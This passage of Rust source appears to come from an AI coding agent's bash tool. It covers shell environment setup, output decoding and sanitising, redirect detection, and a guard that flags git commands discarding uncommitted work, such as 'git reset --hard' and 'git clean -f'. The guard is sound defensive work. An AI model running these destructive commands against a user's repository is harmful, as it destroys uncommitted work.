        for (k, v) in inline_envs {
            cmd.env(k, v);
        }

        // Grok-Build hardening: prevent MSYS2 from rewriting /flags (e.g. /NOLOGO, /DEBUG, /t:Build) into pseudo paths
        cmd.env("MSYS_NO_PATHCONV", "1");
        cmd.env("MSYS2_ARG_CONV_EXCL", "*");
        // Shell env normalization (cross-platform helper): export native-form
        // `$TMPDIR`/`TMP`/`TEMP` and the OS-resolved `$DESKTOP`.
        apply_shell_env(&mut cmd);
        apply_bash_env_rc(&mut cmd);
        apply_jeikcode_home_win(&mut cmd);
        cmd.env("PYTHONUTF8", "1");
        cmd.env("PYTHONIOENCODING", "utf-8:surrogateescape");
        cmd.env("PYTHONUNBUFFERED", "1");

        // Win32 PATH block, not a shell prefix. Git\bin (bash/sh) stays ahead of the
        // WindowsApps WSL alias; Git\usr\bin stays ahead of System32 so GNU find/sort
        // win; an MSVC tools dir already on PATH stays ahead of GNU link.exe.
        // Entries after System32 (cargo, WindowsApps, …) keep that relative order.
        let raw_path = std::env::var("ORIGINAL_PATH")
            .or_else(|_| std::env::var("PATH"))
            .unwrap_or_default();
        let layered_path = build_layered_windows_path(&raw_path, Some(&bash));
        cmd.env("PATH", layered_path);

        let temp_guard = configure_posix_shell_command_with_temp(
            &mut cmd,
            &bash.to_string_lossy(),
            command.as_str(),
            allow_temp_script,
        )?;
        return Ok((cmd, temp_guard));
    }
    // No bash — cmd.exe fallback. Guard against constructs cmd.exe will silently corrupt
    // so the model gets a rewrite directive instead of a wasted turn (#883).
    if let Some(reason) = unsupported_bash_construct(&command) {
        return Err(format!(
            "bash is not installed and cmd.exe cannot run this command: {}. \
             Rewrite for cmd.exe (use `%VAR%` for variables, avoid `$(...)`/backticks/\
             heredocs, use `-F file` for multi-line git commit messages), or install \
             Git Bash / WSL.",
            reason
        ));
    }
    Ok((build_cmd_command(&command), None))
}

/// Decode subprocess output to text. UTF-8 is the fast path; if that fails we first
/// honor the console's OEM codepage (Windows), then use chardetng as a cross-platform
/// fallback. The latter covers commands such as `curl` returning a legacy GB2312/GBK
/// page on macOS/Linux without changing the command or its byte-level semantics.
fn decode_output(bytes: &[u8]) -> String {
    match std::str::from_utf8(bytes) {
        Ok(s) => return s.to_string(),
        // A truncated multibyte tail (no `error_len`) means the valid prefix IS real
        // UTF-8 — lossy it rather than re-routing the whole buffer through a legacy
        // codepage and garbling the good prefix.
        Err(e) if e.error_len().is_none() => return String::from_utf8_lossy(bytes).into_owned(),
        Err(_) => {}
    }
    decode_oem(bytes, console_codepage())
}

/// Decode `bytes` with a Windows OEM/ANSI codepage number. Pure and platform-independent
/// (so it is unit-testable off Windows). Mirrors `jeikcode-core`'s decoder: when the OEM
/// codepage is 65001 ("Beta: Use Unicode UTF-8") the JVM/cmd.exe still emit legacy CJK
/// bytes, so try the CJK codepages; a codepage decode is only trusted when it does not
/// produce mostly replacement characters, else fall back to lossy UTF-8.
fn decode_oem(bytes: &[u8], codepage: u32) -> String {
    // 65001 is UTF-8 (already tried by the caller) → probe the common CJK codepages.
    let candidates: &[u32] = if codepage == 65001 {
        &[936, 950, 932, 949]
    } else {
        &[codepage]
    };
    for &cp in candidates {
        let enc = match cp {
            936 => encoding_rs::GB18030,   // Simplified Chinese (GBK superset)
            950 => encoding_rs::BIG5,      // Traditional Chinese
            932 => encoding_rs::SHIFT_JIS, // Japanese
            949 => encoding_rs::EUC_KR,    // Korean
            _ => continue,
        };
        let (decoded, _, had_errors) = enc.decode(bytes);
        if !had_errors {
            return decoded.into_owned();
        }
        // A mostly-clean decode (a few stray bytes) still beats all-U+FFFD UTF-8; but a
        // decode that is mostly garbage means this wasn't the right codepage.
        let replacements = decoded.chars().filter(|&c| c == '\u{FFFD}').count();
        if replacements > 0 && replacements < decoded.chars().count() / 2 {
            return decoded.into_owned();
        }
    }
    decode_detected(bytes)
}

/// Codex-style best-effort legacy decoder for subprocess output when neither UTF-8 nor
/// a known Windows OEM codepage applies. Detection is only reached for invalid UTF-8,
/// so ordinary command output is byte-for-byte unchanged on the fast path.
fn decode_detected(bytes: &[u8]) -> String {
    let mut detector = chardetng::EncodingDetector::new();
    detector.feed(bytes, true);
    let mut encoding = detector.guess(None, true);
    if encoding == encoding_rs::IBM866 && looks_like_windows_1252_punctuation(bytes) {
        encoding = encoding_rs::WINDOWS_1252;
    }
    let (decoded, _, had_errors) = encoding.decode(bytes);
    if !had_errors {
        decoded.into_owned()
    } else {
        String::from_utf8_lossy(bytes).into_owned()
    }
}

// chardetng can mistake short Windows-1252 strings containing curly quotes/dashes for
// IBM866 because those byte ranges overlap. Keep this deliberately narrow so genuine
// Cyrillic output is not rewritten.
const WINDOWS_1252_PUNCT_BYTES: [u8; 8] = [0x91, 0x92, 0x93, 0x94, 0x95, 0x96, 0x97, 0x99];

fn looks_like_windows_1252_punctuation(bytes: &[u8]) -> bool {
    let mut saw_punctuation = false;
    let mut saw_ascii_word = false;
    for &byte in bytes {
        if byte >= 0xA0 {
            return false;
        }
        if (0x80..=0x9F).contains(&byte) {
            if !WINDOWS_1252_PUNCT_BYTES.contains(&byte) {
                return false;
            }
            saw_punctuation = true;
        }
        saw_ascii_word |= byte.is_ascii_alphabetic();
    }
    saw_punctuation && saw_ascii_word
}

/// Decode a streamed subprocess chunk without replacing a multibyte character split across
/// two reads. UTF-8 can safely emit its valid prefix immediately. For legacy encodings, wait
/// for a line boundary (or EOF) before detecting/decoding so a read boundary cannot bisect a
/// GBK/Big5/Shift-JIS character.
fn decode_stream_chunk(pending: &mut Vec<u8>, bytes: &[u8], eof: bool) -> Option<String> {
    pending.extend_from_slice(bytes);
    if pending.is_empty() {
        return None;
    }

    match std::str::from_utf8(pending) {
        Ok(text) => {
            let text = text.to_owned();
            pending.clear();
            return Some(text);
        }
        Err(error) if error.error_len().is_none() => {
            let valid_up_to = error.valid_up_to();
            if valid_up_to == 0 {
                return None;
            }
            let text = std::str::from_utf8(&pending[..valid_up_to])
                .expect("valid_up_to must end at a UTF-8 boundary")
                .to_owned();
            pending.drain(..valid_up_to);
            return Some(text);
        }
        Err(_) => {}
    }

    let emit_len = if eof {
        pending.len()
    } else {
        pending
            .iter()
            .rposition(|byte| matches!(byte, b'\n' | b'\r'))
            .map_or(0, |index| index + 1)
    };
    if emit_len == 0 {
        return None;
    }
    let text = decode_mixed_span(&pending[..emit_len]);
    pending.drain(..emit_len);
    Some(text)
}

/// Decode a byte span that may MIX UTF-8 text with legacy (GBK/Big5/…) text — the shape
/// of real Windows command output: a native tool's localized line (GBK) sitting between
/// UTF-8 lines from bash/MSYS.
///
/// The span is split into maximal same-class runs at line boundaries: a UTF-8 run is
/// emitted verbatim, and only a legacy run goes to [`decode_output`]. Decoding the whole
/// span with ONE codepage (the previous behavior) garbled every UTF-8 line as soon as a
/// single legacy line appeared in the same read — e.g. `echo "中文"; taskkill /F …` came
/// back as mojibake because taskkill's localized error line pulled the whole span into
/// the GBK decoder.
fn decode_mixed_span(span: &[u8]) -> String {
    // Fast path: nothing legacy in the span (the overwhelmingly common case).
    if let Ok(text) = std::str::from_utf8(span) {
        return text.to_owned();
    }

    let mut ranges: Vec<(bool, usize, usize)> = Vec::new();
    let mut line_start = 0usize;
    for (index, byte) in span.iter().enumerate() {
        if matches!(byte, b'\n' | b'\r') {
            let end = index + 1;
            push_line_range(&mut ranges, span, line_start, end);
            line_start = end;
        }
    }
    if line_start < span.len() {
        push_line_range(&mut ranges, span, line_start, span.len());
    }

    let mut out = String::with_capacity(span.len());
    for (is_utf8, start, end) in ranges {
        let run = &span[start..end];
        if is_utf8 {
            out.push_str(std::str::from_utf8(run).unwrap_or_default());
        } else {
            out.push_str(&decode_output(run));
        }
    }
    out
}

/// Append one line's `[start, end)` to `ranges`, merging it into the previous range when
/// the UTF-8/legacy class matches — so a multi-line legacy block is still handed to the
/// detector as ONE unit (isolated short lines detect poorly).
fn push_line_range(ranges: &mut Vec<(bool, usize, usize)>, span: &[u8], start: usize, end: usize) {
    let is_utf8 = std::str::from_utf8(&span[start..end]).is_ok();
    match ranges.last_mut() {
        Some((last_is_utf8, _, last_end)) if *last_is_utf8 == is_utf8 && *last_end == start => {
            *last_end = end;
        }
        _ => ranges.push((is_utf8, start, end)),
    }
}

#[cfg(windows)]
fn console_codepage() -> u32 {
    extern "system" {
        fn GetOEMCP() -> u32;
    }
    // SAFETY: GetOEMCP takes no args and only reads a process-global codepage value.
    unsafe { GetOEMCP() }
}

#[cfg(not(windows))]
fn console_codepage() -> u32 {
    0 // no OEM codepage off Windows → decode_oem delegates to chardetng
}

/// CSI parameter/intermediate/final consumption. `start` points just past the
/// introducer (`ESC [` or C1 `0x9B`). Returns the index one past the final byte.
/// CSI = (params: 0x30-0x3f) (intermediates: 0x20-0x2f) (final: 0x40-0x7e).
fn consume_csi(bytes: &[u8], start: usize) -> usize {
    let mut j = start;
    while j < bytes.len() && (0x30..=0x3f).contains(&bytes[j]) {
        j += 1;
    }
    while j < bytes.len() && (0x20..=0x2f).contains(&bytes[j]) {
        j += 1;
    }
    if j < bytes.len() {
        j += 1; // consume final byte
    }
    j
}

/// String-sequence consumption for OSC / DCS / SOS / PM / APC. `start` points
/// just past the introducer; scans to the string terminator and returns the
/// index one past it. Terminator = BEL (`0x07`), 7-bit ST (`ESC \`), or 8-bit
/// C1 ST (U+009C, encoded `0xC2 0x9C`). An embedded lone ESC that is not `ESC \`
/// is skipped (matches xterm behaviour).
fn consume_string_sequence(bytes: &[u8], start: usize) -> usize {
    let mut j = start;
    while j < bytes.len() {
        if bytes[j] == 0x07 {
            return j + 1;
        }
        if bytes[j] == 0x1b && j + 1 < bytes.len() && bytes[j + 1] == b'\\' {
            return j + 2;
        }
        if bytes[j] == 0xc2 && j + 1 < bytes.len() && bytes[j + 1] == 0x9c {
            return j + 2;
        }
        j += 1;
    }
    j
}

/// Filter out PowerShell CLIXML stream noise in stderr (e.g. progress records like "正在使用模块...",
/// InformationRecord, etc.) and extract real errors if present.
fn clean_powershell_clixml(s: &str) -> String {
    if !s.contains("#< CLIXML") {
        return s.to_string();
    }
    let had_trailing_newline = s.ends_with('\n') || s.ends_with('\r');
    let mut result = String::new();
    let mut in_error = false;
    let mut error_buf = String::new();

    for line in s.lines() {
        if line.starts_with("#< CLIXML") {
            continue;
        }
        if line.contains("<S S=\"Error\">") {
            in_error = true;
            let start = line.find("<S S=\"Error\">").unwrap() + "<S S=\"Error\">".len();
            let remainder = &line[start..];
            if let Some(end) = remainder.find("</S>") {
                error_buf.push_str(&remainder[..end]);
                in_error = false;
            } else {
                error_buf.push_str(remainder);
            }
            continue;
        }
        if in_error {
            if let Some(end) = line.find("</S>") {
                error_buf.push_str(&line[..end]);
                in_error = false;
            } else {
                error_buf.push_str(line);
            }
            continue;
        }
        if line.trim().starts_with('<') && line.trim().ends_with('>') {
            continue;
        }
        if !line.is_empty() {
            if !result.is_empty() {
                result.push('\n');
            }
            result.push_str(line);
        }
    }

    if !error_buf.is_empty() {
        let cleaned_error = error_buf
            .replace("_x000D__x000A_", "\n")
            .replace("_x000D_", "\n")
            .replace("_x000A_", "\n")
            .replace("_x0020_", " ")
            .replace("&lt;", "<")
            .replace("&gt;", ">")
            .replace("&amp;", "&");
        if !result.is_empty() {
            result.push('\n');
        }
        result.push_str(cleaned_error.trim());
    }

    if had_trailing_newline && !result.is_empty() && !result.ends_with('\n') {
        result.push('\n');
    }

    result
}

/// Strip ANSI escape sequences and resolve `\r` progress-line rewrites so bash
/// output is clean text before it enters the model's context (and, downstream,
/// the TUI). Without this, git hooks / cargo / docker / progress bars emit CSI
/// colour+cursor sequences and `\r` cursor-returns: the escape codes waste tokens
/// and confuse the model, and every intermediate progress-bar frame gets spliced
/// in verbatim. Extends the v1 editor's `sanitize_terminal_output`
/// (`jeikcode-core/src/tool/bash.rs`) with 8-bit C1 introducers and DCS/SOS/PM/APC
/// string sequences.
fn sanitize_terminal_output(s: &str) -> String {
    if s.is_empty() {
        return String::new();
    }
    let had_trailing_newline = s.ends_with('\n') || s.ends_with('\r');
    let s = if s.contains("#< CLIXML") {
        clean_powershell_clixml(s)
    } else {
        s.to_string()
    };
    if s.is_empty() {
        return String::new();
    }
    // Strip ANSI escape sequences in a single byte pass (no `regex` crate). We handle
    // both introducer forms:
    //   * 7-bit: `ESC [` (CSI), `ESC ]` (OSC), `ESC P/X/^/_` (DCS/SOS/PM/APC string
    //     sequences), and any other solo two-byte `ESC X`.
    //   * 8-bit C1: since `s` is valid UTF-8, C1 controls appear as their two-byte
    //     encoding `0xC2 0x8_/0x9_` (e.g. U+009B CSI = `0xC2 0x9B`). We route the
    //     string/CSI introducers accordingly; other lone C1 controls fall through to
    //     the trailing control-character filter below.
    let bytes = s.as_bytes();
    let mut stripped: Vec<u8> = Vec::with_capacity(bytes.len());
    let mut i = 0;
    while i < bytes.len() {
        let b = bytes[i];
        if b == 0x1b && i + 1 < bytes.len() {
            match bytes[i + 1] {
                b'[' => {
                    i = consume_csi(bytes, i + 2);
                    continue;
                }
                // OSC and the DCS/SOS/PM/APC string sequences all run to a string
                // terminator, so share one consumer. (v1 dropped only 2 bytes of
                // `ESC P/X/^/_`, leaking the payload + ST — fixed here.)
                b']' | b'P' | b'X' | b'^' | b'_' => {
                    i = consume_string_sequence(bytes, i + 2);
                    continue;
                }
                _ => {
                    // Two-byte escape (e.g. ESC =, ESC >, ESC M, …) — drop both.
                    i += 2;
                    continue;
                }
            }
        }
        // 8-bit C1 introducers, UTF-8 encoded as `0xC2 0x9_`.
        if b == 0xc2 && i + 1 < bytes.len() {
            match bytes[i + 1] {
                0x9b => {
                    i = consume_csi(bytes, i + 2); // CSI (U+009B)
                    continue;
                }
                // OSC (U+009D) + DCS (U+0090) / SOS (U+0098) / PM (U+009E) / APC (U+009F).
                0x9d | 0x90 | 0x98 | 0x9e | 0x9f => {
                    i = consume_string_sequence(bytes, i + 2);
                    continue;
                }
                _ => {}
            }
        }
        stripped.push(b);
        i += 1;
    }
    // Lossy decode: the strip phase removes whole escape sequences, but a
    // pathological ESC followed by a UTF-8 continuation byte could still
    // produce invalid UTF-8 — lossy keeps us safe without another allocation
    // in the common case.
    let cleaned = String::from_utf8_lossy(&stripped).into_owned();

    // Resolve `\r` progress rewrites and preserve stage newlines so CLI tools (pip,
    // cargo, docker, git) don't concatenate into a single unreadable unbroken line.
    let normalized = cleaned.replace("\r\n", "\n");
    let mut out = String::with_capacity(normalized.len());

    for (idx, line) in normalized.split('\n').enumerate() {
        if idx > 0 {
            out.push('\n');
        }
        let line_ends_with_cr = line.ends_with('\r');
        let trimmed_line = line.trim_end_matches('\r');
        if let Some(pos) = trimmed_line.rfind('\r') {
            out.push_str(&trimmed_line[pos + 1..]);
        } else {
            out.push_str(trimmed_line);
        }
        if line_ends_with_cr && !out.ends_with('\n') {
            out.push('\n');
        }
    }

    if had_trailing_newline && !out.is_empty() && !out.ends_with('\n') {
        out.push('\n');
    }

    // Drop any remaining C0 control characters except tab and newline — they
    // render as glyph garbage and add nothing for the model.
    out.chars()
        .filter(|c| *c == '\n' || *c == '\t' || !c.is_control())
        .collect()
}

/// Cap on live `ctx.progress` bytes for one bash invocation. The final
/// [`ToolResult`] still carries the full (kernel-capped) capture; this only
/// bounds the mid-flight UI/event flood (`yes`, tight loops, huge logs).
const MAX_LIVE_STREAM_BYTES: usize = 256 * 1024;

/// How often a foreground command that has produced NO output reports that it is
/// still alive (`[still running: Ns …]`). Long jobs skip idle rechecks entirely and
/// a redirected command never writes to the pipe, so this is the only UI evidence
/// that the process has not wedged.
const SILENT_RUN_HEARTBEAT: Duration = Duration::from_secs(20);

fn emit_live_chunk(
    progress: &ProgressSink,
    live_sent: &std::sync::atomic::AtomicUsize,
    chunk: &str,
) {
    let text = sanitize_terminal_output(chunk);
    if text.is_empty() {
        return;
    }
    let prev = live_sent.fetch_add(text.len(), std::sync::atomic::Ordering::Relaxed);
    if prev >= MAX_LIVE_STREAM_BYTES {
        return;
    }
    progress.emit(text);
}

/// Append cwd / missing-tool guidance when a command failed for a platform reason
/// the model otherwise retries blindly (relative path vs workspace cwd, `rg` on Windows).
fn annotate_platform_failure(
    mut r: jeikcode_kernel::tool::ToolResult,
    cwd: &std::path::Path,
    original: &str,
    rewritten: &str,
) -> jeikcode_kernel::tool::ToolResult {
    if !r.is_error {
        return r;
    }
    let lower = r.content.to_ascii_lowercase();
    let mut extra = String::new();
    if (lower.contains("command not found")
        || lower.contains("not recognized")
        || lower.contains("no such file or directory"))
        && (lower.contains("rg:")
            || lower.contains("'rg'")
            || lower.contains("`rg`")
            || lower.contains("\\rg")
            || lower.contains("/rg:"))
    {
        extra.push_str(
            "\n[Platform: ripgrep (`rg`) is not installed. Windows Git Bash ships GNU grep, not rg. \
             Use the `grep` tool or `grep -E`. Install with `cargo install ripgrep`.]\n",
        );
    }
    extra.push_str(&format!(
        "\n[cwd: {}]\nRelative paths resolve from this working directory. `cd` into the target repo or pass an absolute path.\n",
        crate::pathnorm::to_display(cwd)
    ));
    if rewritten != original {
        extra.push_str(&format!(
            "[rewritten: `{rewritten}`]\nThe command above is what actually ran after platform rewrites (paths, rg, python3).\n"
        ));
    }
    r.content.push_str(&extra);
    r
}

/// 从子进程的 `ExitStatus` 构造结构化退出状态，供优先级波次门控使用。
/// 保持 `is_error` 既有语义不变：非零退出只填写该状态，不翻转错误位。
fn tool_exit_status(status: &std::process::ExitStatus) -> ToolExitStatus {
    ToolExitStatus {
        success: status.success(),
        code: status.code(),
    }
}

/// 标记“命令已启动并被工具终止”的失败状态（超时、交互挂起、外部停止等）。
/// 这类路径的文本说明已标明终止原因；显式状态可避免被门控误判为成功。
fn killed_exit_status() -> ToolExitStatus {
    ToolExitStatus {
        success: false,
        code: None,
    }
}

fn with_exit_status(mut result: ToolResult, exit_status: ToolExitStatus) -> ToolResult {
    result.exit_status = Some(exit_status);
    result
}

fn with_note(stdout: &[u8], stderr: &[u8], note: &str) -> String {
    let mut s = format_streams(stdout, stderr, None, false);
    if !s.is_empty() && !s.ends_with('\n') {
        s.push('\n');
    }
    s.push_str(note);
    s
}

#[allow(dead_code)]
async fn read_pipe_and_stream(
    reader: &mut (impl tokio::io::AsyncRead + Unpin),
    progress: ProgressSink,
    live_sent: std::sync::Arc<std::sync::atomic::AtomicUsize>,
    captured: std::sync::Arc<std::sync::Mutex<Vec<u8>>>,
    last_byte: std::sync::Arc<std::sync::Mutex<Instant>>,
) {
    let mut buf = vec![0u8; 65536];
    let mut decode_pending = Vec::new();
    loop {
        match reader.read(&mut buf).await {
            Ok(0) => break,
            Ok(n) => {
                *last_byte.lock().unwrap_or_else(|e| e.into_inner()) = Instant::now();
                captured
                    .lock()
                    .unwrap_or_else(|e| e.into_inner())
                    .extend_from_slice(&buf[..n]);
                if let Some(chunk) = decode_stream_chunk(&mut decode_pending, &buf[..n], false) {
                    emit_live_chunk(&progress, live_sent.as_ref(), &chunk);
                }
            }
            Err(_) => break,
        }
    }
    if let Some(chunk) = decode_stream_chunk(&mut decode_pending, &[], true) {
        emit_live_chunk(&progress, live_sent.as_ref(), &chunk);
    }
}

/// Target of a stdout redirect to a real file (`> log`, `>> log`, `&> log`), if any.
///
/// `run_command` reads the child's stdout/stderr PIPES. A command that redirects
/// stdout to a file emits NOTHING on the pipe, so the live pane is empty for the
/// entire run — indistinguishable from a hang. Detecting the target lets the tool
/// say so up front (and point `read` at the file).
///
/// Conservative by design: only an unquoted `>`-family operator whose target is a
/// real file counts. fd dups (`2>&1`, `>&2`, `>&-`), `/dev/null`, `nul`, and
/// stderr-only redirects (`2> err.log`; stdout still streams) return `None`.
pub(crate) fn output_redirect_target(command: &str) -> Option<String> {
    let bytes = command.as_bytes();
    let n = bytes.len();
    let mut in_single = false;
    let mut in_double = false;
    let mut i = 0usize;
    while i < n {
        let c = bytes[i];
        if in_single {
            if c == b'\'' {
                in_single = false;
            }
            i += 1;
            continue;
        }
        if in_double {
            if c == b'\\' && i + 1 < n {
                i += 2;
                continue;
            }
            if c == b'"' {
                in_double = false;
            }
            i += 1;
            continue;
        }
        match c {
            b'\'' => {
                in_single = true;
                i += 1;
            }
            b'"' => {
                in_double = true;
                i += 1;
            }
            b'\\' if i + 1 < n => i += 2,
            b'>' => {
                // Operator position: start, whitespace/separator, fd digit, or `&>`.
                let prev = i.checked_sub(1).map(|p| bytes[p]);
                let operator = match prev {
                    None => true,
                    Some(b' ') | Some(b'\t') | Some(b'\r') | Some(b'\n') | Some(b';')
                    | Some(b'|') | Some(b'&') | Some(b'(') => true,
                    Some(d) if d.is_ascii_digit() => true,
                    _ => false,
                };
                if !operator {
                    i += 1;
                    continue;
                }
                // `2>`/`3>` write another stream; stdout still streams to the pipe.
                let is_stdout = match prev {
                    Some(d) if d.is_ascii_digit() => d == b'1',
                    _ => true,
                };
                let mut j = i + 1;
                while j < n && (bytes[j] == b'>' || bytes[j] == b'|') {
                    j += 1;
                }
                while j < n && (bytes[j] == b' ' || bytes[j] == b'\t') {
                    j += 1;
                }
                if j < n && bytes[j] == b'&' {
                    // `>&2`, `2>&1`, `>&-` — fd dup keeps the pipe live.
                    j += 1;
                    while j < n && bytes[j].is_ascii_digit() {
                        j += 1;
                    }
                    i = j;
                    continue;
                }
                // Read the (possibly quoted) target word.
                let (target, next) = if j < n && (bytes[j] == b'\'' || bytes[j] == b'"') {
                    let quote = bytes[j];
                    let start = j + 1;
                    let mut k = start;
                    while k < n && bytes[k] != quote {
                        if quote == b'"' && bytes[k] == b'\\' && k + 1 < n {
                            k += 2;
                        } else {
                            k += 1;
                        }
                    }
                    (command[start..k.min(n)].to_string(), (k + 1).min(n))
                } else {
                    let start = j;
                    let mut k = start;
                    while k < n
                        && !matches!(
                            bytes[k],
                            b' ' | b'\t' | b'\r' | b'\n' | b';' | b'&' | b'|' | b')' | b'>' | b'<'
                        )
                    {
                        k += 1;
                    }
                    (command[start..k].to_string(), k)
                };
                i = next.max(i + 1);
                if !is_stdout {
                    continue;
                }
                let normalized = target.replace('\\', "/").to_ascii_lowercase();
                if target.is_empty()
                    || normalized == "/dev/null"
                    || normalized == "nul"
                    || normalized == "nul:"
                    || normalized == "$null"
                {
                    continue;
                }
                return Some(target);
            }
            _ => i += 1,
        }
    }
    None
}

fn format_streams(
    stdout: &[u8],
    stderr: &[u8],
    exit: Option<(bool, Option<i32>)>,
    incremental: bool,
) -> String {
    // Mixed-encoding aware: a legacy (GBK) line must not drag the UTF-8 lines with it.
    let stdout = sanitize_terminal_output(&decode_mixed_span(stdout));
    let stderr = sanitize_terminal_output(&decode_mixed_span(stderr));
    let mut s = String::new();
    if !stdout.is_empty() {
        s.push_str(&stdout);
    }
    if !stderr.trim().is_empty() {
        if !s.is_empty() && !s.ends_with('\n') {
            s.push('\n');
        }
        s.push_str("[stderr]\n");
        s.push_str(&stderr);
        if stderr.contains("unexpected EOF while looking for matching") {
            s.push_str("\n[Self-Healing Guidance: Shell command failed with an unmatched quote or quote escaping conflict. For complex inline Python/Node scripts on Windows, consider: 1. Pass `shell: \"powershell\"`; 2. Write the code to a file via `write_file` and execute it; 3. Ensure balanced quotes.]\n");
        } else if stderr.contains("字符串缺少终止符")
            || stderr.contains("The string is missing the terminator")
        {
            s.push_str("\n[Self-Healing Guidance: PowerShell command failed with an unterminated string. In PowerShell, `\\\"` inside double quotes is treated as an escaped quote rather than string closing; prefer single quotes `'...'` for strings/paths with backslashes (e.g. `TrimEnd('\\\\')`).]\n");
        }
    }
    match exit {
        None => s,
        Some((true, Some(0))) | Some((true, _)) => {
            if s.trim().is_empty() {
                if incremental {
                    "[exit code 0]".to_string()
                } else {
                    "(no output)".to_string()
                }
            } else {
                s
            }
        }
        Some((_, Some(code))) => {
            let marker = format!("[exit code {code}]");
            if s.trim_end().ends_with(&marker) {
                s
            } else {
                if !s.is_empty() && !s.ends_with('\n') {
                    s.push('\n');
                }
                s.push_str(&marker);
                s
            }
        }
        Some((_, None)) => {
            if !s.is_empty() && !s.ends_with('\n') {
                s.push('\n');
            }
            s.push_str("[process terminated by signal]");
            s
        }
    }
}

/// Whether a `git checkout` operand is (heuristically) a FILE pathspec rather than a
/// branch/ref/tag. Branch names — even with slashes or version dots (`release/v5.0.0`,
/// `feature/foo`, `v1.2.3`) — must NOT match, so we key on leading-dot / trailing-slash paths, a
/// KNOWN source/config file-extension set, and common extensionless project files — NOT on `/` or
/// any dot (both appear in branch/tag names). Operand is assumed already lowercased.
///
/// This is a heuristic: an unknown extension or an unusual extensionless filename that shares no
/// marker with a path (`git checkout weirdname`) is treated as a branch and slips through — the
/// residual blind spot the persona RISKY-ACTIONS rule backstops. False NEGATIVES (miss a discard)
/// are the risk; we bias the markers below toward catching real files.
fn git_operand_looks_like_pathspec(arg: &str) -> bool {
    // Operands may arrive quoted (`"src/main.rs"`); strip one layer so the ext check sees the path.
    let arg = arg.trim_matches(|c| c == '"' || c == '\'');
    if arg.is_empty() || arg.starts_with('-') {
        return false; // a flag / ref, not a path operand
    }
    // `.`/`..`/`./x`/`../x`, dotfiles (`.gitignore`, `.env`), and directory pathspecs (`src/`).
    if arg == "."
        || arg == ".."
        || arg.starts_with("./")
        || arg.starts_with("../")
        || arg.starts_with('.')
        || arg.ends_with('/')
    {
        return true;
    }
    // Extensionless files that are unmistakably working-tree paths, not branch/tag names.
    const EXTENSIONLESS_FILES: &[&str] = &[
        "makefile",
        "gnumakefile",
        "dockerfile",
        "containerfile",
        "gemfile",
        "rakefile",
        "procfile",
        "jenkinsfile",
        "vagrantfile",
        "brewfile",
        "license",
        "readme",
        "changelog",
        "notice",
        "authors",
        "copying",
    ];
    if EXTENSIONLESS_FILES.contains(&arg) {
        return true;
    }
    const FILE_EXTS: &[&str] = &[
        "rs",
        "ts",
        "tsx",
        "js",
        "jsx",
        "mjs",
        "cjs",
        "py",
        "go",
        "java",
        "kt",
        "kts",
        "c",
        "cc",
        "cpp",
        "cxx",
        "h",
        "hh",
        "hpp",
        "rb",
        "php",
        "cs",
        "swift",
        "scala",
        "clj",
        "ex",
        "exs",
        "erl",
        "hs",
        "ml",
        "dart",
        "zig",
        "nim",
        "toml",
        "json",
        "yaml",
        "yml",
        "xml",
        "html",
        "htm",
        "css",
        "scss",
        "sass",
        "less",
        "md",
        "mdx",
        "txt",
        "lock",
        "sql",
        "proto",
        "graphql",
        "gradle",
        "sh",
        "bash",
        "zsh",
        "fish",
        "ps1",
        "bat",
        "cmd",
        "ini",
        "cfg",
        "conf",
        "env",
        "properties",
        "tf",
        "cmake",
        "vue",
        "svelte",
        "astro",
    ];
    let ext = arg.rsplit('.').next().unwrap_or("");
    ext != arg && FILE_EXTS.contains(&ext) // `ext != arg` ⇒ the name actually contained a `.`
}

/// Detects a git subcommand that DISCARDS uncommitted work — the reported data-loss footgun.
/// Single, whitespace-robust owner for `checkout <pathspec>` / `switch --force` / `restore <file>`
/// / `reset --hard` / `clean -f` (so all discard forms are caught consistently regardless of
/// spacing). Branch/tag operations are left alone. `git stash` is intentionally NOT flagged — it
/// is recoverable via `git stash list` / `pop`. (`git push --force` / `branch -D` / history
/// rewrites are a different category, handled by the substring table.)
fn git_worktree_discard(cmd: &str) -> Option<&'static str> {
    let mut it = cmd.split_whitespace().peekable();
    // A compound part may lead with a shell keyword from a for/while/if BODY (`… ; do git
    // checkout . ; done`) — skip them so the loop body is still inspected.
    while let Some(&kw) = it.peek() {
        if matches!(kw, "do" | "then" | "else" | "{") {
            it.next();
        } else {
            break;
        }
    }
    let first = it.next()?;
    if first.rsplit('/').next().unwrap_or(first) != "git" {
        return None; // not a git invocation (path-qualified `/usr/bin/git` still matches)
    }
    // Skip git's global options to reach the subcommand. Value-taking global flags consume the
    // FOLLOWING token too (unless glued with `=`). `-C` lowercases to `-c`.
    const VALUE_FLAGS: &[&str] = &[
        "-c",
        "--git-dir",
        "--work-tree",
        "--namespace",
        "--exec-path",
    ];
    let mut sub: Option<&str> = None;
    let mut args: Vec<&str> = Vec::new();
    while let Some(t) = it.next() {
        if sub.is_none() {
            if t.starts_with('-') {
                if !t.contains('=') && VALUE_FLAGS.contains(&t) {
                    it.next(); // skip the flag's separate value token
                }
                continue;
            }
            sub = Some(t);
        } else {
            args.push(t);
        }
    }
    match sub? {
        // `git restore <file>` discards working-tree changes. `--staged` WITHOUT `--worktree`
        // only unstages (fully recoverable) → not a discard.
        "restore" => {
            let staged = args.iter().any(|a| *a == "--staged" || *a == "-s");
            let worktree = args.iter().any(|a| *a == "--worktree" || *a == "-w");
            if staged && !worktree {
                return None;
            }
            Some("git restore (discards uncommitted working-tree changes)")
        }
        // A force flag, an explicit pathspec separator / current-dir / glob, or a file-looking
        // operand ⇒ this overwrites uncommitted files. A bare branch/tag operand (or `-b` create)
        // has none of these → safe. Checking the markers (not a branch whitelist) means
        // `checkout --detach -- file` and `checkout -b tmp -- .` are still caught.
        "checkout" | "switch" => {
            let discards = args.iter().any(|a| {
                matches!(
                    *a,
                    "--" | "." | ".." | "*" | "-f" | "--force" | "--discard-changes"
                )
            }) || args.iter().any(|a| git_operand_looks_like_pathspec(a));
            discards.then_some("git checkout/switch that overwrites uncommitted file changes")
        }
        "reset" => args
            .iter()
            .any(|a| matches!(*a, "--hard" | "--merge" | "--keep"))
            .then_some("git reset --hard/--merge/--keep (discards uncommitted changes)"),
        // `git clean` only deletes with `-f`/`--force` (short flags may bundle: `-fd`, `-xdf`).
        "clean" => args
            .iter()
            .any(|a| {
                *a == "--force" || (a.starts_with('-') && !a.starts_with("--") && a.contains('f'))
            })
            .then_some("git clean -f (deletes untracked files)"),
        _ => None,
    }
}

/// Classify a shell command as destructive (returns `Some(reason)`) or not (`None`).
/// Strip bash line comments so a `#…` note can't smuggle a scary substring past the
